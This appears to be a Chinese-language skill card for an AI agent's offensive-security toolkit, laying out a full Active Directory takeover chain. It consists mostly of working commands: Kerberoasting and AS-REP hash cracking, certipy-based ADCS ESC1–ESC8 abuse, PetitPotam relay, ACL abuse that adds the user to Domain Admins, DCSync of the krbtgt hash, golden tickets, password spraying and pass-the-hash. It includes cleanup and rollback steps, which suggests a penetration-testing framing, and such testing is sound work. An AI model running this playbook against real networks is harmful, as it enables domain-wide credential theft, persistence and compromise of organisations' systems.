---
name: ad-domain-dominance
aliases: ["怎么把域管拿到手", "Pwn3d之后该干嘛", "拿SYSTEM还不是域管", "金票怎么造出来"]
description: >-
  确认是域环境、要拿域管时用。触发：88/389/636/3268 开放、`nltest /dsgetdc` 或 `net view /domain` 出域、
  `net group "Domain Admins"` 有内容、域成员机上出现 `(Pwn3d!)`、拿到 `SYSTEM` 但还不是域管。
  链：Kerberoast → AS-REP → ADCS ESC → ACL 滥用 → DCSync → 金票，每步带判据与回滚。
  补充触发词：ACL、写权限、GenericAll、WriteDACL、ForceChangePassword、GenericWrite、
  kerberoast、SPN、爆破、AS-REP、GetUserSPNs。
tags: [ad-domain-dominance, 域控, kerberoast, ACL]
group: postexp
chain_stage: ⑪ 拿权后·域
absorbed:
  - AD-ATTACK-CHAIN（§二 Kerberos / §四 ACL / §五 ADCS / §六 域控接管）
  - kerberos-pentesting / kerberos-advanced-attack
  - adcs-pentest / adcs-certipy-attack
  - active-directory-acl-abuse / ad-acl-abuse / ad-delegation-attack
version: 1.0.0
---

# 域环境提权（到域管）

## 一、触发信号

- 端口指纹：`88`（KDC）+ `389`（LDAP）+ `445` + `3268`（GC）落同一台 = 域控候选。
- 主机侧：`systeminfo` 里 `Domain:` 非 `WORKGROUP`；`whoami /groups` 出现 `S-1-5-21-*`；`nltest /dsgetdc:<DOM>` 返回 DC；`net config workstation` 出域名。
- 凭据面：`nxc smb` 出 `(Pwn3d!)`、`secretsdump` 出 `krbtgt:502:`、`klist` 有 `krbtgt/<DOM>`。
- 报错文案：`KRB_AP_ERR_SKEW`、`KDC_ERR_BADOPTION`（无协议转换权）、`STATUS_NOLOGON_WORKSTATION_TRUST_ACCOUNT`、`rpc_s_access_denied`、`certipy` 的 `[!] Vulnerabilities`。

## 二、判据

| 级别 | 判定 | 门槛 |
|---|---|---|
| `ad-confirmed` | `secretsdump -just-dc-ntlm` 打出 `krbtgt:502:` 的 NTLM；或用域管凭据在 DC 上拿到回显 | 必须见 `krbtgt` 行；只有 `[+]` 登录成功不算 |
| `ad-unverified` | 找到可注册模板 / 可写 ACL / 可 roast 的 SPN，但未兑现成域管 | 进台账 + 附 `certipy find` 原文 |
| `ad-hint` | 只有 SPN 列表、只有 `TRUSTED_FOR_DELEGATION` 标记、只有模板名 | 记来源查询与原始输出 |
| `false-positive` | 把成员服务器本地管理员当域管；把自己新建的机器/用户账号当战果；`MachineAccountQuota=0` 还写 RBCD 可行 | 记排除原因与实测返回 |

硬门槛：DCSync 必须出现 `krbtgt:502:`；ADCS 必须拿到 `Got TGT` + `NT Hash` 双输出；ACL 必须能 `dacledit -action read` 复查到刚写的条目。

## 三、命令（六步，每步带判据）

### 3.0 前置（三连 + 时钟）

```bash
nxc smb <DC> -u '<USER>' -p '<PASS>' -d '<DOM>'
nxc ldap <DC> -u '<USER>' -p '<PASS>' -d '<DOM>' --query "(&(objectClass=domain))" "lockoutThreshold" "minPwdLength"
ntpdate -u <DC> 2>/dev/null; date -u          # 偏差 >5min 之后全 KRB_AP_ERR_SKEW
bloodhound-python -d '<DOM>' -u '<USER>' -p '<PASS>' -ns <DC> -c All --zip
```

### 3.1 Kerberoast（任意域账号即可，单请求低噪声）

```bash
GetUserSPNs.py '<DOM>/<USER>:<PASS>' -dc-ip <DC> -request -outputfile /tmp/kerb.txt
GetUserSPNs.py '<DOM>/<USER>:<PASS>' -dc-ip <DC> -request-user svc_sql -outputfile /tmp/svc_sql.txt
hashcat -m 13100 /tmp/kerb.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
hashcat -m 19700 /tmp/kerb.txt /usr/share/wordlists/rockyou.txt        # 目标只支持 AES 时
```

**判据**：输出行以 `$krb5tgs$23$*`（RC4）或 `$krb5tgs$18$*`（AES）开头；`hashcat` 收尾 `Status...........: Cracked` 给明文。明文立刻 `nxc smb <DC> -u svc_sql -p '<明文>'` 复核一次，别把破解结果当结论。

### 3.2 AS-REP Roasting（不需要任何有效凭据）

```bash
GetNPUsers.py '<DOM>/' -usersfile /tmp/users.txt -no-pass -dc-ip <DC> -format hashcat -outputfile /tmp/asrep.txt
GetNPUsers.py '<DOM>/<USER>:<PASS>' -dc-ip <DC> -request -outputfile /tmp/asrep2.txt
hashcat -m 18200 /tmp/asrep.txt /usr/share/wordlists/rockyou.txt
```

**判据**：输出 `$krb5asrep$23$<user>@<DOM>:...`；`-m 18200` 破出明文。名单来源：`enum4linux-ng -A <DC>`、`nxc ldap --users`、`rpcclient -c enumdomusers`。

### 3.3 ADCS ESC（一条 `find` 定生死，再按 ESC 号打）

```bash
certipy find -u '<USER>@<DOM>' -p '<PASS>' -dc-ip <DC> -vulnerable -stdout
certipy find -u '<USER>@<DOM>' -p '<PASS>' -dc-ip <DC> -vulnerable -json -output /tmp/adcs
nxc ldap <DC> -u '<USER>' -p '<PASS>' -M adcs
```

```bash
# ESC1：模板允许自定义 SAN + Client Auth EKU + 低权可注册
certipy req -u '<USER>@<DOM>' -p '<PASS>' -ca '<CA>' -template '<VULN-TPL>' -upn 'administrator@<DOM>' -dc-ip <DC>
certipy auth -pfx administrator.pfx -dc-ip <DC> -domain '<DOM>'          # 出 TGT + NT Hash
# ESC2：Any Purpose / 无 EKU 模板
certipy req -u '<USER>@<DOM>' -p '<PASS>' -ca '<CA>' -template '<ESC2-TPL>' -upn 'administrator@<DOM>' -dc-ip <DC>
# ESC3：注册代理两步
certipy req -u '<USER>@<DOM>' -p '<PASS>' -ca '<CA>' -template 'EnrollmentAgent' -dc-ip <DC>
certipy req -u '<USER>@<DOM>' -p '<PASS>' -ca '<CA>' -template 'User' -on-behalf-of '<DOM>\administrator' -pfx agent.pfx -dc-ip <DC>
# ESC4：对模板有写权限 → 改成 ESC1 形态，打完必须还原（-save-old 是回滚依据）
certipy template -u '<USER>@<DOM>' -p '<PASS>' -template '<TPL>' -save-old -dc-ip <DC>
certipy template -u '<USER>@<DOM>' -p '<PASS>' -template '<TPL>' -dc-ip <DC>
# ESC6：CA 开了 EDITF_ATTRIBUTESUBJECTALTNAME2
certipy req -u '<USER>@<DOM>' -p '<PASS>' -ca '<CA>' -template 'User' -upn 'administrator@<DOM>' -dc-ip <DC>
# ESC7：对 CA 有 ManageCA
certipy ca -u '<USER>@<DOM>' -p '<PASS>' -ca '<CA>' -add-officer '<USER>' -dc-ip <DC>
certipy ca -u '<USER>@<DOM>' -p '<PASS>' -ca '<CA>' -enable-template 'SubCA' -dc-ip <DC>
# ESC8：HTTP 端点 NTLM 中继到 CA（另一终端强制 DC 认证）
certipy relay -ca '<CA-HOST>' -template 'DomainController'
petitpotam.py -u '<USER>' -p '<PASS>' -d '<DOM>' <VPS> <DC>
```

**判据**：`[*] Got certificate with UPN 'administrator@<DOM>'` + `[*] Got TGT` + 打印 `NT Hash`，三行齐才算 ESC 兑现。

### 3.4 ACL 滥用（错配的关系，不改密码也能上位）

```bash
# 读：谁对我、我对谁有什么权限
dacledit.py -action read -target-dn 'DC=<DOM-DN>' -dc-ip <DC> '<DOM>/<USER>:<PASS>'
dacledit.py -action read -target 'CN=<VICTIM>,CN=Users,DC=<DOM-DN>' -dc-ip <DC> '<DOM>/<USER>:<PASS>'
```

```bash
# 链 A：WriteDacl on 域根 → 给自己加 DCSync → 兑现
dacledit.py -action write -rights DCSync -principal '<USER>' -target-dn 'DC=<DOM-DN>' -dc-ip <DC> '<DOM>/<USER>:<PASS>'
secretsdump.py -just-dc-ntlm '<DOM>/<USER>:<PASS>'@<DC>
# 链 B：GenericAll on User → targeted kerberoast（不改密，最不惊动）
Set-DomainObject -Identity <VICTIM> -Set @{serviceprincipalname='fake/svc'}
GetUserSPNs.py '<DOM>/<USER>:<PASS>' -dc-ip <DC> -request-user <VICTIM> -outputfile /tmp/t.txt
hashcat -m 13100 /tmp/t.txt /usr/share/wordlists/rockyou.txt
# 链 C：GenericAll on Computer → RBCD
addcomputer.py -computer-name 'FAKE$' -computer-pass 'P@ssw0rd123!' -dc-ip <DC> '<DOM>/<USER>:<PASS>'
rbcd.py -action write -delegate 'FAKE$' -dc-ip <DC> '<DOM>/<USER>:<PASS>' -target '<TGT>$'
getST.py -spn cifs/<TGT>.<DOM> -impersonate Administrator -dc-ip <DC> '<DOM>/FAKE$':'P@ssw0rd123!'
# 链 D：WriteOwner → 拿 WriteDacl → FullControl
owneredit.py -action write -new-owner '<USER>' -target 'CN=<VICTIM>,CN=Users,DC=<DOM-DN>' -dc-ip <DC> '<DOM>/<USER>:<PASS>'
dacledit.py -action write -rights FullControl -principal '<USER>' -target 'CN=<VICTIM>,...' -dc-ip <DC> '<DOM>/<USER>:<PASS>'
net rpc group addmem "Domain Admins" '<USER>' -U '<DOM>/<USER>%<PASS>' -S <DC>
```

**判据**：`dacledit -action read` 复查出现 `Allow <Right>`；`rbcd.py -action read -target '<TGT>$'` 回显 `FAKE$` 的 SID；`addmem` 回 `Success` 后 `nxc smb <DC>` 出现 `(Pwn3d!)`。

### 3.5 DCSync（终点站之一）

```bash
secretsdump.py -just-dc-ntlm '<DOM>/<USER>:<PASS>'@<DC>
secretsdump.py -just-dc-user krbtgt '<DOM>/<USER>:<PASS>'@<DC>
secretsdump.py -just-dc -outputfile /tmp/dcsync '<DOM>/<USER>:<PASS>'@<DC>
```

**判据**：出现 `[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)` 且列出 `krbtgt:502:`。前提是持 `DS-Replication-Get-Changes` + `-All`（Domain Admins / Enterprise Admins 天然有，或 §3.4 链 A 刚加的）。

### 3.6 金票（krbtgt 到手后的长效控制）

```bash
ticketer.py -nthash '<KRBTGT_NTLM>' -domain '<DOM>' -domain-sid '<DOM-SID>' -groups 512,513,518,519,520 -user-id 500 -duration 10 Administrator
export KRB5CCNAME=/tmp/Administrator.ccache; klist
impacket-psexec -k -no-pass '<DOM>/Administrator@<DC>.<DOM>'
secretsdump.py -k -no-pass '<DC>.<DOM>'
```

**判据**：`klist` 显示 `krbtgt/<DOM>@<DOM>` 且有效期等于 `-duration`；`psexec -k` 直接 SYSTEM。krbtgt 改密两次即全链失效——金票是最后一步，不是中途加速器。

### 补充：hunt-ntlm-info 的可执行细节

> 源卡 `hermes-skills/security/hunt-ntlm-info/SKILL.md`（18396 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**Payload & Detection Patterns**

```bash
# Most one-shot curl runs DON'T return Type-2 because the connection closes.
# Use this as a quick probe to confirm NTLM is offered:
curl --max-time 30 --connect-timeout 10 -sk -I -H "Authorization: NTLM TlRMTVNTUAABAAAAB4IIogAAAAAAAAAAAAAAAAAAAAAGAbEdAAAADw==" \
  "https://target.example/_api/web/CurrentUser" 2>&1 | grep -i "WWW-Authenticate"
```

**Real Impact Examples**

```bash
NetBIOS Domain Name:    <CustomerName>
NetBIOS Computer Name:  WIN-XXXXXXXXXXX
DNS Domain Name:        customer.parent-corp.example
DNS Computer Name:      WIN-XXXXXXXXXXX.customer.parent-corp.example
DNS Tree Name:          customer.parent-corp.example
Timestamp:              2026-05-13T15:55:37.922Z
```

**Attack Surface Signals**

```bash
WWW-Authenticate: NTLM
WWW-Authenticate: Negotiate
WWW-Authenticate: NTLM, Negotiate
WWW-Authenticate: Negotiate, NTLM
```

### 补充：offensive-active-directory 的可执行细节

> 源卡 `hermes-skills/security/offensive-active-directory/SKILL.md`（13847 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**Persistence**

```bash
# Requires krbtgt NT hash (from DCSync)
impacket-ticketer -nthash <krbtgt-NT> -domain-sid S-1-5-21-... -domain corp.local Administrator
KRB5CCNAME=Administrator.ccache impacket-psexec -k -no-pass dc.corp.local
```

**Engagement Cheatsheet**

```bash
# 1. Anonymous LDAP enum (no creds)
ldapsearch -x -H ldap://dc -s base -b "" "(objectclass=*)"
nxc ldap dc -u '' -p '' --users

# 2. Null SMB session
nxc smb dc -u '' -p '' --shares
impacket-rpcclient -U '' dc -no-pass

# 3. Password spray (low and slow)
nxc smb dc -u users.txt -p 'Winter2025!' --continue-on-success

# 4. Once authed: full enum + BloodHound
bloodhound-python -d corp.local -u user -p pass -ns dc -c All --zip

# 5. Identify attack path → execute → loot → persist
```

**Lateral Movement**

```bash
# PTH with NT hash
nxc smb 10.0.0.0/24 -u admin -H <NThash> --local-auth
impacket-psexec corp/admin@target -hashes :<NThash>

# Overpass-the-Hash (NT hash → TGT, useful for Kerberos-only targets)
Rubeus.exe asktgt /user:admin /rc4:<NThash> /ptt
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 一枚普通域账号 | 先 roast、再 ACL、再 ADCS（§3.1→§3.4） | 本卡；名单支撑 `osint-people-mail` |
| SPN 账号明文 | 判它是不是某服务的管理员，横向到那台 | `lateral-movement` |
| ADCS 证书 → NT Hash | 直接 DCSync（§3.5） | 本卡 |
| 域管凭据 | 拿域控，做持久化与票据 | `windows-persistence` |
| krbtgt hash | 金票 + 域内长效控制 | 本卡 §3.6；交付归 `evidence-index` |
| NTDS.dit 全量 | 离线解析全森林 hash，做复用面 | `host-credential-harvest` |
| 域内多台同口令 | 批量验证并画横向面 | `lateral-movement` §3.2 |

## 五、常见假阴性（这几条会把"能打"判成"打不动"）

1. **`KDC_ERR_BADOPTION` 就判委派不可用**：那是"该账号没有协议转换权"，改走 RBCD，不是委派不存在。
2. **`certipy find` 不带 `-vulnerable`**：全量输出里 `ESC` 标记容易漏看，必须 `-vulnerable -stdout` 再判。
3. **Kerberoast 只请求 RC4**：目标禁 RC4 时 `-m 13100` 永远破不出来，改 `-m 19700` 重破，别判"hash 坏了"。
4. **AS-REP 用空 users 文件跑**：`-usersfile` 是本地名单，没覆盖到就等于没测；先落名单再跑。
5. **DCSync 报 `rpc_s_access_denied` 就判权限不够**：试 `-use-vss` 或换到 DC 本机执行；ACL 刚写完需重新绑定 LDAP 会话才生效。
6. **`MachineAccountQuota=0` 时判 RBCD 死**：还可以用已控主机的机器 hash 写 `msDS-AllowedToActOnBehalfOfOtherIdentity`，不必新建机器账号。

## 六、清理与留痕

- ACL 逐条还原（`dacledit -action restore` 或按改前 DACL 反向写）；伪造机器账号必删：`addcomputer.py -method delete -computer-name 'FAKE$' -dc-ip <DC> '<DOM>/<USER>:<PASS>'`。
- ESC4 用 `-save-old` 备份还原；ESC7 撤掉 CA officer；ESC8 中继结束停 relay 与 coercion；申请过的证书 `certipy ca -revoke` 吊销。
- 留痕四件套：**目标对象 DN + 改前 DACL + 改后 DACL + 还原命令**；ADCS 附 `certipy find` 原文与 `Got TGT` 输出。
- DCSync 时间锚点：4662 事件 `Properties` 含 `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2`。

## 七、与相邻卡的分工

`lateral-movement` 用凭据打机器，本卡把机器上的身份**升级成域级控制**；两者共用 impacket，判据完全不同（命令回显 vs `krbtgt:502:`）。
